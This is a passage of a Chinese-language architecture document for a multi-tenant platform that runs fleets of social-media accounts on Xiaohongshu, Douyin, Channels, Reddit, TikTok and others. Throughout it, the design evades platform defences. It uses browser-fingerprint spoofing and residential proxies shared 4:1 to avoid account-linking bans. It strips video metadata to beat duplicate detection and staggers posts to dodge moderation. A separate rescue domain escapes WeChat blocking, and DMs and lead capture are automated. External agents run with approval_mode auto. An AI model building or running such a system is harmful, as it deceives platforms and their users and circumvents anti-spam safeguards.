| **6** | 发完帖杀容器，`T+90s` 用宿主机无 Cookie 匿名 HTTP 验活，404 即判 AutoMod 熔断全波次 | ① 视频号无桌面公开 URL；小红书无实时 `xsec_token`+Cookie 100% 返 `302->404/登录墙`（且审核需 2~20m）；抖音无 `__ac_signature` 返滑块页 → **上线即 100% 误杀正常战役**！② 多租户共用观察代理池精准第 90 秒首读会成为平台**反向关联并案封号的蜜罐**！ | **双轨原生验活 + 零跨租户观察池**：① 封闭创作者后台（小红书/抖音/视频号/TikTok）在**作者自身 `作品管理`** 验 `已发布/审核中`（`T+0` 防误存草稿 + `T+24h` 脉搏顺带采真实过审与收藏量）；② 公开论坛（Reddit/linux.do）走**同租户异源代理**三态验活（`403`/登录墙 = `inconclusive` 绝不误熔断，仅真 `[removed]` 墓碑熔断）。 |
| **7** | 宿主机裸 Python HTTP 走住宅代理侦察 + `--disk-cache-size=48MB` 缓存 | ① 同一住宅 IP 同时发出 Python OpenSSL `JA4` 与 `Camoufox` Firefox `JA4` 指纹直接报废代理信誉；② `Camoufox` 忽略 Chromium 缓存参数（需配 Gecko `browser.cache.disk.capacity`），且不排除热池 `_sync_tree` 会引发每次退房 8000 个碎文件拷贝风暴与跨代理 `ETag` 追踪。 | 封闭站侦察统一走 **1 个登录态 `scout` 浏览器工位**；同时配齐 Chromium 与 `Camoufox` `32MB` 冷槽静态缓存（排除热池拷贝，切换代理 IP 时自动清空缓存）。 |
| **8** | 建 4 张重 CRM 表 + `SQLite FTS5 trigram` 全文索引 | ① `trigram` 至少需 3 字符，**所有中文双字高频词（`"报价"`/`"价格"`/`"货代"`/`"合作"`）100% 无法命中索引**，退化为全表扫描；② `TaskStore` 现为单连接单 `RLock`，30+ 张物理 B-tree 与 FTS 写放大严重阻塞 12 路工作线程。 | **SQLite 读写连接分离**（单写锁 + 线程本地只读 WAL 连接）；**少建 3 张表、不用 `FTS5 trigram`**——直接扩展 `account_roster` 与 `interaction_ledger`，仅增 **1 张带 `custom_fields_json` 的 `leads` 表**（标准索引 + Python 双字/分词精确过滤 `<3ms`）。 |
| **9** | 新绑账号一刀切关 14 天 `incubating` 禁闭静默刷爱好帖 | **二阶退费死亡谷**：客户首月付钱绑进 2 个三年老号 + 8 个新号，若前 14 天 `0 发帖 0 线索` 只耗代理流量，第 3 天 90% 退款！ | **Day-0 老号主页 OCR 自动识别粉丝/Karma 直通高权快车道** + **Day-0 免发帖先交付高意向线索与回复草稿** + 新号仅锁外链/私信但首日允许纯干货互助回帖涨权重。 |
| **10** | 把 7 大创作者后台步骤硬编码写死在 `skills.py` 前缀头部 | **三阶提示词腐烂**：平台每月灰度改版，一旦旧 Tab 消失，头部硬编码指令压倒真实像素，模型对着空白盲点 3 次导致先遣熔断，逼迫每月发版改代码。 | 代码只留跨十年不变的物理定律（灰钮禁点、100% 进度门禁）；站点经验外置为条件式 `site_packs/<site>.json`，**先遣连败 2 次自动剥离旧包退回纯视觉裸跑自愈并隔离旧包**。 |
| **11** | 50~100 号掉 Cookie 靠实时推 15 分钟一次性短链扫码、只扫 Chromium `expires_utc`，且免登直连主域名 | ① 首日同批绑 20 个号 → 第 7 天同日过期撞死 `max_rescue_per_tenant=4` 抛 `RescueSlotsExhaustedError`（且若隔夜挂起 `RescueCoordinator` 会占死几十条工作/心跳线程）；② `Camoufox` 用 `cookies.sqlite` (`moz_cookies.expiry` Unix 秒) 而非 Chromium WebKit 微秒，且视频号/抖音服务端常在 3~7 天提前踢掉表面有效期 180 天的本地 Cookie；③ `cgroup.freeze` 定格二维码 60 秒即过期且分不清哪部物理手机；④ 免登短链转进微信打码群 → 30 天内红页封杀整站主域名！ | ① `hibernated_rescue` 释放 `max_rescue_per_tenant=4`，且**隔夜待重登直接落库 `needs_checkin` 退出线程（0 挂起线程过夜）**；② 退房双核兼容扫描 Chromium/Camoufox Cookie 并叠加 **`last_login_verified_at + 平台经验会话寿命`** 提前 24~36h 错峰续期；③ 日常掉线汇入**按物理手机（`device_label`）分组的早间集中连扫台**（点开始热刷活码）；④ 独立救急域名 + **30 天团队 PIN `HttpOnly` 设备绑定**。 |

---

## 5. 破而后立的终局架构方案（`v1.4` 精益内核 + `v1.5` 战役无限画布全链路）

```mermaid
flowchart TB
  subgraph Entry["双模接入层：独立开箱闭环 OR 外部 Agent / 画布驱动"]
    CanvasUI["Web 战役与分镜无限画布 (/console Canvas)<br>(锚定资产卡 -> 分镜/图文生成 -> 账号×4:1代理矩阵 -> 私信战况)"]
    ExtAgent["外部个人助手 / 企业 Agent (Claude Code / DSH / OpenClaw)<br>标准 MCP / REST 直连 (默认 auto 零双脑摩擦)"]
  end

  subgraph Commander["内置可插拔总管 Harness (src/sky/commander.py, 空闲 0MB)"]
    Backend["CommanderBackend 可插拔驱动<br>1. native_deepseek (默认主力: ~340行纯Python, 0守护进程, >95%缓存, ~$0.003/次)<br>2. acp_stdio (本地对接 DSH / Codex ACP)<br>3. claude_cli (--bare --restricted --tools '' 零宿主机逃逸沙箱)"]
    Toolbelt["单一安全咽喉 LegionToolbelt (Biba 污点锁 + Mandate 每日预算/4:1代理配额锁)<br>+ SalesPlaybook 沙盒挑刺演练器"]
  end

  subgraph MediaRouter["薄多模态弹药网关 & 诚实素材路由 (0 本地 GPU)"]
    GenAPI["可插拔生图/生视频 API 路由 (Nano Banana / Image / Seedance / 可灵 + BYOK)<br>统一写入 credits_ledger 算力点账本"]
    AssetGate["诚实素材防关联路由:<br>跨平台 1:M 0.05s 无损去元数据 (-map_metadata -1 -c copy)<br>同平台 1:N 硬锁 1原视频限1号 (引导多母本分镜 或 1主帖+N首评/图文/问答协同)"]
  end

  subgraph Execution["零 CDP 纯视觉蜂群执行层 (Linux X11 + Camoufox 真机指纹)"]
    Pacer["双层 Cox 错峰发车器 (同站全局 3-15m + 同 4:1 代理 IP 2.5x 间隔)<br>+ Day-0 老号 OCR 快车道 & 连续信任分包络"]
    Packs["可证伪条件式 site_packs/*.json (7大创作者后台避坑, 连败2次自动剥离裸跑自愈)<br>+ Chromium/Camoufox 双核 32MB 冷槽缓存 (换代理即清)"]
    Checkin["日常掉线早间按物理手机分组连扫签到台 (热刷活二维码) + 30天团队PIN防打码群域名隔离"]
  end

  subgraph DataAndVerify["精益读写分离数据仓 & 双轨原生验活"]
    VerifyTrack["双轨验活: 封闭后台看自身[作品管理](T+0防草稿 / T+24h采过审+收藏CES)<br>公开论坛走同租户异源代理三态验活 (仅真[removed]熔断)"]
    LeanDB["SQLite WAL (单写锁 + 线程本地只读连接)<br>扩展 account_roster & interaction_ledger + 极简弹性 leads 表 (<3ms 双字检索)<br>高意向(>=85分) 1秒推送企微/飞书/SCRM lead_captured 卡片"]
  end

  CanvasUI & ExtAgent -->|"同一份 CampaignFlowDAG JSON"| Backend
  Backend --> Toolbelt
  Toolbelt --> GenAPI --> AssetGate --> Pacer
  Pacer --> Packs & Checkin --> VerifyTrack --> LeanDB
  LeanDB -. "T+24h 收藏/播放战果 SitRep 反哺创意与信任分" .-> Backend
```

### 5.1 内置可插拔总管 Harness（`src/sky/commander.py`）
- **为什么既不裸奔也不绑死任何一家外部 CLI**：
  1. **默认 `native_deepseek`（SaaS 多租户与开箱自用首选）**：纯 Python ~340 行有界 `max_turns=6` OODA 循环，零 Node.js 依赖、空闲 `0 MB` 内存、50 租户并发唤醒总内存 `<100 MB`；复用 `planner_deepseek.py` 连接池、保持单轮工具步内 `thinking` 推理链完整，并将 `SYSTEM + BRAND.md (≤1600字 § 分隔)` 按 24h Epoch 冻结在最前缀，吃满 DeepSeek `0.1×` 缓存价（单次战役排兵成本仅 **\$0.0025~\$0.012**，比 Claude API 省 **20~60 倍**，且 100% 符合商业多租户合规条款）。
  2. **可选 `acp_stdio`（对接 `DSH` / `Codex`）与 `claude_cli`（对接本机 `Claude Code`）**：仅在 `self_hosted` 单主模式下开放一键切换；子进程运行于 `0o700` 空临时目录、**强制显式白名单洗净 `env`（彻底剥离宿主机 `DEEPSEEK_API_KEY` 与租户主密钥）**、经运行时 CLI 能力预检剥离全部内置宿主机 `Bash/Read/Write` 工具（如 `--tools ""` / `--strict-mcp-config`），仅通过短期租户令牌回调本机回环 `/mcp` 的 `LegionToolbelt`，彻底根绝网页提示词注入导致宿主机 RCE 或密钥外泄。
  3. **对外标准 MCP / REST**：外部个人助手直连时默认 `approval_mode="auto"`，零双重审批摩擦；合上笔记本后服务端内置 `native_deepseek` 按 `LegionMandate` 每日预算上限继续 7×24 滚动推进长程战役。

### 5.2 全链路打通与「战役/分镜无限画布」（`CampaignFlowDAG`）
吸收微盟「星创 + 星枢 + 星联」全链路高客单价优势，但用 **AI 原生、Agent 与人类同源的数据结构** 实现：
- **底层统一协议 `CampaignFlowDAG`（`v1.4` 定死 JSON Schema 与后端执行，`v1.5` 渲染交互式无限画布 UI）**：
  - `anchor_assets[]`：商品实拍图、品牌视觉锚点、固定出镜角色特征卡、合规禁词表（解决跨分镜/跨账号跑偏）；
  - `scout_node`：指定监控平台与关键词/竞品源 + `0~100` 购买意图评分阈值；
  - `creative_nodes[]`：分镜脚本或图文卡片节点——既可接收外部已生成素材，也可直接调用内置**薄多模态路由网关（`MediaGenProvider`：支持火山 `Seedance`、可灵、Nano Banana / `Image` 等官方 API，SaaS 模式扣减租户 `credits_ledger` 算力点，自托管模式支持 BYOK 零差价）**；
  - `ab_test_gate_node`（可选极简阈值赛马门禁）：拿 1~2 个探路号先测 A/B 钩子或封面，在 `T+2h~3h` 按 `bookmarks / views` 阈值选出胜出分支（底层复用 `Canary -> awaiting_canary` 状态机，**严格自洽铁律 #5：胜出后严禁同平台将同一原视频直发多号，仅允许跨平台无损放大，或同平台按胜出钩子结构调用 `CreativeGen` 生成差异化图文/新分镜母本及首评问答协同**）；
  - `matrix_publish_node`：绑定目标账号池、地域分池 `4:1` 代理 IP 组、双层 Cox 错峰策略及 `parent_post_id + delay_s` 首评延时引导策略；
  - `engage_inbox_node`：绑定私信开口与评论应答剧本（上线前通过内置**双 Agent 挑刺沙盒演练 `rehearse_sales_playbook`** 自动模拟 5 类买家问答打分，替代传统 SaaS ¥800/10 个的人工代配剧本），达 `≥85 分` 高意向秒推企微/飞书/SCRM Webhook。
- **为什么这套画布架构远优于传统重型编辑器**：外部 Agent 只需发一段 JSON 就能编排整条「侦察→生片→百号分发→私信截流」流水线；人类老板打开网页看到的则是左锚点、中分镜审片、右百号云工位实时战况的无限画布，修改任意节点两边实时同步。

### 5.3 极简高并发存储层与商业计量字段（拒绝 30 表膨胀）
1. **SQLite WAL 读写彻底分离**：`TaskStore` 保留单一写锁连接，读路径统一走 `threading.local()` 只读连接（`query_only=ON`），`/console` 画布刷新、MCP 长轮询与 12 路工作线程写步进日志零锁争用。
2. **只增 1 张业务表 + 原地扩展现有表 + 吸收全套商业配额/扣点字段**：
   - 扩展 `tenants`：新增 `media_accounts_quota`（默认 20）、`proxy_ips_quota`（默认 5，内置 `4:1` 代理自动分配器）、`credits_balance`（算力点余额，支持 `copy_generate / image_gen / video_gen / trend_search / dm_reply / bot_rehearsal` 标准动作扣点账本 `usage_ledger`）。
   - 扩展 `account_roster`：新增 `trust_score`（Day-0 老号 OCR 自动定 70 分快车道，新号 15 分渐进解锁）、`device_label`（对应物理工作手机编号，如 `2号机·8841`）、`cookie_expires_at`、`assigned_proxy_id`、`voice_card_json`。
   - 扩展 `interaction_ledger`：新增 `post_group_id`、`parent_id`（串推/首评树）、`live_status`（`submitted | under_review | live_confirmed | shadow_dropped | removed`）、`metrics_json`（`T+24h/7d` 播放、点赞、**收藏 `bookmarks`**、评论、转化线索数）。
   - 新增唯一业务表 **`leads`**：承接跨平台高意向潜客与结构化采集档案（含 `intent_score 0..100`、`promo_allowed` 版规门禁、`stage`、`custom_fields_json` 动态行业扩展，基于标准二级索引 + Python 分词实现中英文双字词 `<3ms` 100% 精确检索）。

---

## 6. 跨会话交叉评审开放问题与拍板定论（2026-12-17 收口）

以下 4 个边界问题已完成跨会话源码交叉评审并经主人（`nate`）于 `2026-12-17` 拍板定案：

1. **`4:1` 代理 IP 复用下的跨平台 vs 同平台编组策略**：当租户拥有 20 个媒体账号与 5 条静态住宅代理 IP 时，最优默认分配器应优先跨平台混编还是同平台串行？
   - **已拍板定论**：采用**「先按 `CN / GLOBAL` 地域池物理隔离 → 同地域池内优先跨平台正交绑 4 个不同平台 → 同平台溢出才走单并发 `15~25m` 错峰 + 异构指纹」**的三级分配器。既吃满跨平台 4 号真并发且零同站连坐，又严防国内平台（小红书/抖音/视频号）与海外平台（Reddit/X/TikTok US）错绑同一出口 IP；底层以 `assigned_proxy_id / egress_ip` 分桶取代仅看网关域名的旧 `proxy_asn_group`。
2. **封闭平台 `作品管理` 巡检频率与算力平衡**：二次回采真实审核结果与收藏/播放数据放在 `T+4h` 还是统一搭便车在次日 `T+24h` 日常脉搏唤醒最划算？
   - **已拍板定论**：**分级巡检**——**先遣号 / 赛马探路号走 `T+0`（原地 3s 防草稿）+ `T+2h~3h` 早筛**（第一时间揪出隐形违禁词审核驳回/限流，防止后续大部队踩雷）；**普通跟进大部队走 `T+0` + `T+24h` 日常脉搏零额外冷启搭便车回采**。
3. **`CampaignFlowDAG` JSON 最小完备集**：是否需要在 `v1.4` 显式纳入赛马节点？
   - **已拍板定论**：**Schema 在 `v1.4` 一步固化 `ABTestGateNode`（确保 `v1.5` 画布零迁移直接挂载），后端仅做复用 `Canary -> awaiting_canary` 的极简确定性阈值放行**；同时硬锁防风控自洽约束——胜出后只允许**跨平台原片无损放大**或**同平台异构图文/新分镜裂变 + 首评问答承接**，严禁同平台多号直发同一支原视频。
4. **Linux 真机实测与 `v1.4` 切片的并行边界**：如何与正在等待 Linux/DSH 真机验收的 Issues `#14`–`#22`（`v1.2 + v1.3`）并行而不撞代码？
   - **已拍板定论**：执行**文件免冲突隔离并行**——架构方先行推进 `tasks.py`、`campaign.py`、`proxy.py`、新增 `commander.py` 与 `site_packs/*.json`；凡触碰容器与图形底座（`slot_executor.py`、`desktop.py`、`Dockerfile*`）的改动，待 Linux 实测方回传 `#14`–`#22` 首轮真机冒烟回执后再合入。
